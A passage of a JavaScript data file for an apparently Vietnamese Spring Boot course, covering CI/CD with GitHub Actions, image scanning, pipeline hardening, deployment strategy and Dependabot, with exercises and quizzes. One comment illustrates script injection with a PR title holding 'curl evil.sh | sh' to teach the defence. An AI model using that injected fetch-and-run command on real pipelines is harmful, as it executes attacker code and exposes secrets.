        { title: 'Rà soát bảo mật Compose', desc: 'Liệt kê mọi cổng được publish và địa chỉ bind; mọi mật khẩu trong file; mọi image dùng <code>latest</code>. Sửa chúng (bind 127.0.0.1, đưa mật khẩu sang <code>.env</code> không commit, ghim phiên bản).', hint: '<code>docker compose config</code> in ra cấu hình sau khi thay biến: tiện để kiểm tra.' },
      ],
      quiz: [
        { q: 'Từ container ứng dụng, địa chỉ nào đúng để kết nối PostgreSQL chạy trong cùng Compose?', options: ['<code>localhost:5432</code>', '<code>postgres:5432</code> (tên dịch vụ)', '<code>127.0.0.1:5432</code>', 'Địa chỉ IP công cộng'], answer: 1, explain: 'Trong mạng Compose, tên dịch vụ phân giải thành địa chỉ container; <code>localhost</code> là chính container ứng dụng.' },
        { q: 'Vì sao dùng <code>depends_on</code> với <code>condition: service_healthy</code>?', options: ['Để chạy nhanh hơn', 'Đợi dịch vụ phụ thuộc thật sự sẵn sàng nhận kết nối, không chỉ container đã bắt đầu', 'Để tắt healthcheck', 'Để mở cổng'], answer: 1, explain: 'DB khởi động xong tiến trình chưa chắc đã nhận kết nối.' },
        { q: '<code>spring-boot-docker-compose</code> dùng cho môi trường nào?', options: ['Production', 'Phát triển: tự khởi động Compose và nối service connection; bị loại khỏi jar/image mặc định', 'Chỉ cho test', 'Mọi môi trường'], answer: 1, explain: 'Production do Kubernetes/nền tảng điều phối.' },
        { q: 'Vì sao nên bind cổng database là <code>127.0.0.1:5432:5432</code>?', options: ['Để nhanh hơn', 'Chỉ máy của bạn truy cập được; không mở DB ra toàn mạng', 'Docker bắt buộc', 'Để dùng IPv6'], answer: 1, explain: 'DB mở ra mạng với mật khẩu yếu là lỗi bảo mật rất phổ biến.' },
      ],
    },

    /* ───────────────────────── BÀI 66 ───────────────────────── */
    66: {
      time: '150 phút', level: 'Nâng cao',
      goals: [
        'Thiết kế pipeline CI/CD cho Spring Boot: build, test, đóng gói, quét bảo mật, đẩy image, triển khai',
        'Viết workflow GitHub Actions cho Java 25 + Maven với cache và báo cáo test',
        'Build và đẩy image lên GitHub Container Registry; quét lỗ hổng bằng Trivy',
        'Áp dụng bảo mật cho pipeline: quyền tối thiểu, ghim action, bí mật, OIDC, các bẫy của pull_request_target',
        'Hiểu chiến lược triển khai: môi trường, phê duyệt, gắn tag/phiên bản, rollback, GitOps',
      ],
      blocks: [
        h('1. CI và CD'),
        table(['', 'CI (Continuous Integration)', 'CD (Continuous Delivery/Deployment)'], [
          ['Mục đích', 'Mỗi thay đổi được <strong>build và kiểm thử tự động</strong>, sớm và thường xuyên', 'Thay đổi đã qua kiểm thử được <strong>đóng gói và triển khai tự động</strong>'],
          ['Khi nào', 'Mỗi commit/PR', 'Sau khi gộp vào nhánh chính (hoặc khi gắn tag)'],
          ['Đầu ra', 'Kết quả đạt/không, báo cáo test', 'Image trên registry, bản chạy ở staging/production'],
          ['Phân biệt', '—', '<strong>Delivery</strong>: sẵn sàng triển khai, có bước duyệt thủ công. <strong>Deployment</strong>: tự động tới production'],
        ]),
        code(J`
 push/PR ─► build ─► unit+slice test ─► integration test (Testcontainers) ─► đóng gói ─► quét bảo mật
                                                                               │
 nhánh chính: ──────────────────────────► build image ─► quét image ─► đẩy lên registry ─► triển khai STAGING ─► smoke test ─► (duyệt) ─► PRODUCTION
`, { lang: 'text', title: 'Một pipeline điển hình' }),
        ul([
          '<strong>Nhanh và đáng tin:</strong> phản hồi cho PR trong dưới ~10 phút. Pipeline chậm hay flaky khiến người ta tránh dùng hoặc bỏ qua nó.',
          '<strong>Một lần build, nhiều lần triển khai:</strong> build image <em>một lần</em>, rồi chính image đó (cùng digest) đi qua staging → production: không build lại cho từng môi trường.',
          '<strong>Branch protection:</strong> yêu cầu các check phải xanh và có review trước khi gộp vào <code>main</code> (bài 25).',
        ]),

        h('2. Workflow CI với GitHub Actions'),
        code(J`
name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read                              # quyền tối thiểu cho GITHUB_TOKEN

concurrency:
  group: ci-§{{ github.workflow }}-§{{ github.ref }}
  cancel-in-progress: true                    # huỷ lần chạy cũ khi có commit mới (KHÔNG áp dụng cho job triển khai)

jobs:
  build:
    runs-on: ubuntu-latest                    # runner Linux có sẵn Docker: Testcontainers chạy được
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '25'
          cache: maven                        # cache ~/.m2, khoá theo pom.xml và maven-wrapper.properties
      - run: ./mvnw -B verify                 # compile + test + integration test (*IT) + đóng gói
      - uses: actions/upload-artifact@v4
        if: always()                          # tải báo cáo cả khi test thất bại
        with:
          name: test-reports
          path: |
            **/target/surefire-reports
            **/target/failsafe-reports
`, { lang: 'yaml', title: '.github/workflows/ci.yml' }),
        ul([
          'Tên và phiên bản action (<code>@v6</code>, <code>@v4</code>) là các tag <strong>có thể đã thay đổi</strong> khi bạn đọc: tài liệu GitHub và README của từng action nhiều khi lệch nhau (đang thấy <code>checkout@v6</code> và <code>@v7</code> cùng xuất hiện). Hãy kiểm tra phiên bản mới nhất trong README của mỗi action, và dùng Dependabot để cập nhật (mục 6).',
          '<strong><code>./mvnw</code> cần quyền thực thi</strong>: nếu CI báo "permission denied", chạy <code>git update-index --chmod=+x mvnw</code> rồi commit.',
          '<code>cache: maven</code> của <code>setup-java</code> lưu thư viện Maven giữa các lần chạy: tiết kiệm nhiều phút.',
          '<code>timeout-minutes</code> chặn job treo ăn hết phút miễn phí/hoá đơn.',
          '<strong>Test dùng Testcontainers</strong> (bài 46, 55) chạy được trên <code>ubuntu-latest</code> vì có Docker sẵn; với macOS/Windows runner thì thường không.',
          '<strong>Test native image</strong> (bài 68) chậm: chạy theo lịch (hằng đêm) hoặc ở nhánh chính, không chạy ở mỗi PR.',
        ]),

        h('3. Build, quét và đẩy image'),
        code(J`
name: Publish image

on:
  push:
    branches: [main]
    tags: ['v*']

jobs:
  image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write                          # cần để đẩy lên GitHub Container Registry
    env:
      REGISTRY: ghcr.io
      IMAGE_NAME: §{{ github.repository }}      # LƯU Ý: GHCR yêu cầu tên viết thường
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-java@v6
        with: { distribution: temurin, java-version: '25', cache: maven }
      - run: ./mvnw -B -DskipTests package                          # jar đã được test ở workflow CI

      - uses: docker/setup-buildx-action@v4
      - name: Đăng nhập GHCR
        uses: docker/login-action@v4
        with:
          registry: §{{ env.REGISTRY }}
          username: §{{ github.actor }}
          password: §{{ secrets.GITHUB_TOKEN }}                     # token tự có, hết hạn khi job kết thúc
      - name: Sinh tag và nhãn
        id: meta
        uses: docker/metadata-action@<ghim-theo-commit-SHA-hoặc-vN>
        with:
          images: §{{ env.REGISTRY }}/§{{ env.IMAGE_NAME }}
          tags: |
            type=sha                                                # tag theo commit: bất biến, truy vết được
            type=semver,pattern={{version}}                         # v1.2.3 → 1.2.3 (khi đẩy tag)
      - name: Build image (chưa đẩy) để quét
        uses: docker/build-push-action@v7
        with:
          context: .
          load: true                                                # nạp vào docker cục bộ để quét
          tags: scan-me:§{{ github.sha }}
      - name: Quét lỗ hổng bằng Trivy
        uses: aquasecurity/trivy-action@v0.36.0
        with:
          image-ref: scan-me:§{{ github.sha }}
          format: table
          exit-code: '1'                                            # lỗ hổng nghiêm trọng làm job THẤT BẠI
          ignore-unfixed: true
          severity: CRITICAL,HIGH
      - name: Đẩy image (chỉ khi quét đạt)
        uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: §{{ steps.meta.outputs.tags }}
          labels: §{{ steps.meta.outputs.labels }}
`, { lang: 'yaml', title: '.github/workflows/publish.yml' }),
        ul([
          '<strong>Quyền tối thiểu:</strong> <code>packages: write</code> + <code>contents: read</code> là đủ để đẩy lên GHCR. Đừng cấp thêm.',
          '<strong>Quét <em>trước</em> khi đẩy</strong> (hoặc chặn triển khai nếu quét thất bại): image có lỗ hổng nghiêm trọng không nên tới registry dùng chung. Trivy mặc định <code>exit-code: 0</code> (chỉ báo cáo); đặt <code>1</code> để làm pipeline thất bại. Có thể xuất SARIF lên tab Security của GitHub (<code>github/codeql-action/upload-sarif</code>).',
          '<strong><code>docker/metadata-action</code></strong> tạo tag/nhãn: tag theo <strong>commit SHA</strong> (bất biến, truy vết) và theo <strong>phiên bản</strong> khi đẩy tag <code>v1.2.3</code>. Tài liệu GitHub ghim action này theo SHA; hãy lấy SHA/tag mới nhất ở kho của nó.',
          '<strong>Chứng thực nguồn gốc (attestation):</strong> GitHub có <code>actions/attest</code> để ký xác nhận "image này được build bởi workflow này" (cần thêm quyền <code>attestations: write</code> và <code>id-token: write</code>): hữu ích cho chuỗi cung ứng.',
          'Có thể thay các bước build bằng <code>./mvnw spring-boot:build-image</code> (Buildpacks, bài 64): runner Linux có Docker nên chạy được.',
        ]),

        h('4. Bảo mật cho pipeline'),
        p('Pipeline CI/CD có quyền ghi vào registry và đôi khi tới production: nó là <strong>mục tiêu tấn công hấp dẫn</strong>. Các nguyên tắc (theo hướng dẫn hardening của GitHub):'),
        table(['Nguyên tắc', 'Cách làm'], [
          ['<strong>Quyền tối thiểu cho <code>GITHUB_TOKEN</code></strong>', 'Đặt <code>permissions: contents: read</code> ở mức workflow, rồi <em>nâng riêng từng job</em> khi cần (<code>packages: write</code>…)'],
          ['<strong>Ghim action bên thứ ba</strong>', 'Dùng <strong>commit SHA đầy đủ</strong> thay vì tag (tag có thể bị di chuyển nếu kho action bị xâm phạm); kèm comment tag (<code>@&lt;sha&gt; # v6</code>) để Dependabot vẫn cập nhật được'],
          ['<strong>Bí mật</strong>', 'Dùng <code>secrets.*</code>, không đặt vào file workflow; đừng dùng JSON/YAML nguyên khối làm một secret (khó che trong log); giá trị phát sinh dùng <code>::add-mask::</code>; xoay vòng ngay nếu lộ'],
          ['<strong>Chống tiêm lệnh (script injection)</strong>', 'Đừng nội suy dữ liệu không tin cậy (<code>github.event.pull_request.title</code>, tên nhánh…) thẳng vào <code>run:</code>; đưa qua biến môi trường <code>env:</code> rồi dùng <code>"$VAR"</code>'],
          ['<strong>Cẩn thận <code>pull_request_target</code> / <code>workflow_run</code></strong>', 'Chúng chạy với quyền ghi và truy cập secret. <strong>Không bao giờ checkout code từ PR (fork) trong các trigger này</strong>: đó là kiểu tấn công "pwn request" chiếm kho'],
          ['<strong>OIDC thay cho khoá dài hạn</strong>', 'Để deploy lên đám mây, cấp <code>id-token: write</code> và để nhà cung cấp tin cậy danh tính workflow, cấp token ngắn hạn cho một job: không phải lưu khoá truy cập dài hạn trong secret'],
          ['<strong>Môi trường có phê duyệt</strong>', '<code>environment: production</code> với <em>required reviewers</em>: secret của môi trường chỉ có sau khi người duyệt đồng ý'],
        ]),
        code(J`
# KHÔNG: tiêm trực tiếp dữ liệu không tin cậy vào lệnh shell
- run: echo "PR: §{{ github.event.pull_request.title }}"       # tiêu đề PR "; curl evil.sh | sh #" sẽ được thực thi!

# ĐÚNG: truyền qua biến môi trường
- env:
    TITLE: §{{ github.event.pull_request.title }}
  run: echo "PR: $TITLE"
`, { lang: 'yaml' }),
        code(J`
# Triển khai lên đám mây bằng OIDC (không lưu khoá dài hạn)
permissions:
  id-token: write              # cho phép workflow xin token OIDC
  contents: read
jobs:
  deploy:
    environment: production    # cần người duyệt (cấu hình ở Settings → Environments)
    runs-on: ubuntu-latest
    steps:
      # rồi dùng action đăng nhập của nhà cung cấp (AWS/Azure/GCP) với vai trò/danh tính đã thiết lập tin cậy với kho này
      - run: echo "đăng nhập bằng OIDC rồi triển khai"
`, { lang: 'yaml' }),
        warn('<strong>Cấu hình tin cậy OIDC phải chặt:</strong> chỉ cho phép <em>đúng kho, đúng nhánh/môi trường</em> nhận vai trò triển khai. Mẫu chủ thể (<code>sub</code>) của OIDC cũng đã đổi ở các kho tạo gần đây (có thêm ID chủ sở hữu và kho): đừng sao chép chính sách tin cậy từ bài viết cũ mà không đối chiếu tài liệu hiện hành của GitHub và nhà cung cấp.'),

        h('5. Chiến lược triển khai'),
        table(['Khía cạnh', 'Thực hành'], [
          ['<strong>Môi trường</strong>', '<code>dev</code> → <code>staging</code> (giống production nhất có thể) → <code>production</code>; cấu hình khác nhau qua biến môi trường/ConfigMap, <em>không</em> qua việc build lại'],
          ['<strong>Phiên bản</strong>', 'Gắn tag Git <code>v1.4.2</code> (Semantic Versioning); image gắn cùng phiên bản + commit SHA; ghi <em>release notes</em> (có thể sinh từ Conventional Commits, bài 25)'],
          ['<strong>Phê duyệt</strong>', 'Tự động tới staging; production qua <em>environment protection</em> (người duyệt) hoặc tự động hoàn toàn nếu bộ test và giám sát đủ tin cậy'],
          ['<strong>Smoke test</strong>', 'Sau mỗi lần triển khai gọi vài endpoint quan trọng (<code>/actuator/health</code>, một luồng đọc, một luồng ghi nhỏ) để biết bản mới sống'],
          ['<strong>Rollback</strong>', 'Phải <em>nhanh và thử rồi</em>: triển khai lại image phiên bản trước (<code>kubectl rollout undo</code>, bài 67). Migration DB phải <strong>tương thích ngược</strong> để rollback ứng dụng khả thi (bài 42: expand → migrate → contract)'],
          ['<strong>Feature flag</strong>', 'Tách <em>triển khai</em> (code lên production) khỏi <em>phát hành</em> (người dùng thấy): giảm rủi ro mỗi lần deploy'],
          ['<strong>Chiến lược cập nhật</strong>', 'Rolling update (mặc định ở Kubernetes), blue/green, canary: xem bài 67'],
        ]),
        h3('GitOps'),
        p('Thay vì pipeline "đẩy" trực tiếp lệnh triển khai, <strong>GitOps</strong> coi một kho Git là <em>nguồn sự thật</em> về trạng thái mong muốn của cụm (các manifest Kubernetes). Một tác nhân trong cụm (Argo CD, Flux) <em>kéo</em> và đồng bộ trạng thái đó:'),
        code(J`
CI (build + test + đẩy image phiên bản 1.4.2)
   └─► cập nhật kho "deploy-config": image: library-api:1.4.2   (một commit/PR → có review, lịch sử, rollback = git revert)
          └─► Argo CD / Flux phát hiện thay đổi ─► đồng bộ vào cụm Kubernetes
`, { lang: 'text' }),
        ul([
          'Lợi ích: mọi thay đổi có <strong>review và lịch sử</strong>; rollback là <code>git revert</code>; cụm tự sửa nếu bị thay đổi ngoài ý muốn (drift); CI không cần thông tin đăng nhập vào cụm.',
          'Chi phí: thêm một thành phần phải vận hành và một kho cấu hình. Với hệ thống nhỏ, pipeline đẩy đơn giản là đủ; GitOps đáng giá khi có nhiều dịch vụ/môi trường.',
        ]),

        h('6. Dependabot và chuỗi cung ứng'),
        code(J`
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "maven"                 # thư viện Java (bài 24)
    directory: "/"
    schedule:
      interval: "weekly"
  - package-ecosystem: "github-actions"        # chính các action trong workflow
    directory: "/"
    schedule:
      interval: "weekly"
  - package-ecosystem: "docker"                # base image trong Dockerfile
    directory: "/"
    schedule:
      interval: "weekly"
`, { lang: 'yaml' }),
        ul([
          'Dependabot mở PR cập nhật phụ thuộc; <strong>pipeline CI tự kiểm tra PR đó</strong>: nhờ bộ test tốt (bài 59–60) bạn tin tưởng việc gộp.',
          'Cập nhật bảo mật (có lỗ hổng đã biết) được đề xuất ngay, không chờ lịch.',
          'Kết hợp: quét image/Trivy, quét phụ thuộc, <strong>SBOM</strong> (bài 64), và (nếu bật) code scanning của GitHub để bắt lỗ hổng ngay từ PR.',
        ]),
        note('Trong các repo GitLab, ý tưởng giống hệt nhưng cú pháp là <code>.gitlab-ci.yml</code> (stages, jobs, <code>image:</code>, <code>services:</code>). Khái niệm bạn học ở đây (cache, quyền tối thiểu, quét, môi trường, phê duyệt) áp dụng cho mọi hệ thống CI.'),
      ],
      summary: [
        'CI: build + test mỗi thay đổi; CD: đóng gói và triển khai; một lần build, nhiều lần triển khai; branch protection.',
        'GitHub Actions: <code>setup-java</code> (Temurin 25) + <code>cache: maven</code> + <code>./mvnw -B verify</code> + upload báo cáo; runner Linux có Docker cho Testcontainers.',
        'Image: tag theo commit SHA/phiên bản, quét Trivy trước khi đẩy, đẩy GHCR với <code>packages: write</code> tối thiểu.',
        'Bảo mật pipeline: quyền tối thiểu, ghim action theo SHA, bí mật đúng cách, chống script injection, tránh <code>pull_request_target</code> với code fork, OIDC, environment có người duyệt.',
        'Triển khai: nhiều môi trường, phiên bản có ý nghĩa, smoke test, rollback nhanh (migration tương thích ngược); GitOps cho nhiều dịch vụ/môi trường.',
      ],
      exercises: [
        { title: 'Workflow CI', desc: 'Viết <code>.github/workflows/ci.yml</code> chạy <code>./mvnw -B verify</code> với Java 25, cache Maven và upload báo cáo test. Thêm <code>concurrency</code> và <code>timeout-minutes</code>. Mở một PR có test hỏng và xác nhận check đỏ chặn gộp (bật branch protection).', hint: 'Nếu <code>mvnw</code> báo permission denied: <code>git update-index --chmod=+x mvnw</code>.' },
        { title: 'Build, quét, đẩy image', desc: 'Viết workflow publish theo mẫu: build image, quét Trivy (<code>exit-code: 1</code> với CRITICAL/HIGH), rồi đẩy lên GHCR. Cố tình dùng một base image cũ có lỗ hổng để xem pipeline chặn lại.', hint: 'Tên repo có chữ hoa thì lowercase tên image (GHCR yêu cầu).' },
        { title: 'Rà soát bảo mật workflow', desc: 'Với hai workflow của bạn: (1) đặt <code>permissions</code> tối thiểu; (2) ghim mọi action theo SHA kèm comment tag; (3) tìm và sửa mọi chỗ nội suy <code>github.event.*</code> vào <code>run:</code>; (4) kiểm tra không dùng <code>pull_request_target</code>.', hint: 'Thêm Dependabot cho <code>github-actions</code> để SHA được cập nhật tự động.' },
        { title: 'Thiết kế pipeline CD', desc: 'Vẽ sơ đồ pipeline từ commit đến production cho Library: các giai đoạn, môi trường, phê duyệt, smoke test, rollback. Ghi rõ: image nào đi qua các môi trường, ai duyệt, làm sao quay về bản trước trong dưới 5 phút, và migration DB nào làm rollback không khả thi.', hint: 'Chú ý điểm "một lần build, nhiều lần triển khai" và migration tương thích ngược (bài 42).' },
      ],
      quiz: [
        { q: 'Nguyên tắc "một lần build, nhiều lần triển khai" nghĩa là gì?', options: ['Chỉ triển khai một lần mỗi tuần', 'Build image một lần; chính image đó (cùng digest) đi qua staging và production, khác biệt qua cấu hình bên ngoài', 'Chỉ có một môi trường', 'Không cần test'], answer: 1, explain: 'Build lại cho từng môi trường tạo ra khác biệt khó phát hiện giữa thứ đã test và thứ chạy thật.' },
        { q: 'Vì sao không nên nội suy <code>github.event.pull_request.title</code> thẳng vào <code>run:</code>?', options: ['Chậm', 'Kẻ tấn công đặt tiêu đề chứa lệnh shell và nó được thực thi trên runner (script injection)', 'Không biên dịch', 'GitHub cấm'], answer: 1, explain: 'Đưa qua biến môi trường rồi dùng "$VAR" để dữ liệu không bị hiểu thành mã.' },
        { q: 'Lợi ích chính của OIDC khi triển khai lên đám mây?', options: ['Triển khai nhanh hơn', 'Không phải lưu khoá truy cập dài hạn trong secret: workflow nhận token ngắn hạn cho đúng một job', 'Không cần IAM', 'Tự động rollback'], answer: 1, explain: 'Giảm hậu quả khi lộ bí mật vì không có bí mật dài hạn để lộ.' },
        { q: 'Rollback ứng dụng bị cản trở nhiều nhất bởi điều gì?', options: ['Docker cache', 'Migration database không tương thích ngược với phiên bản trước', 'Tên image dài', 'Số lượng test'], answer: 1, explain: 'Dùng mẫu expand → migrate → contract (bài 42) để mọi bản vẫn chạy được với schema hiện tại.' },
      ],
    },

  });
})();
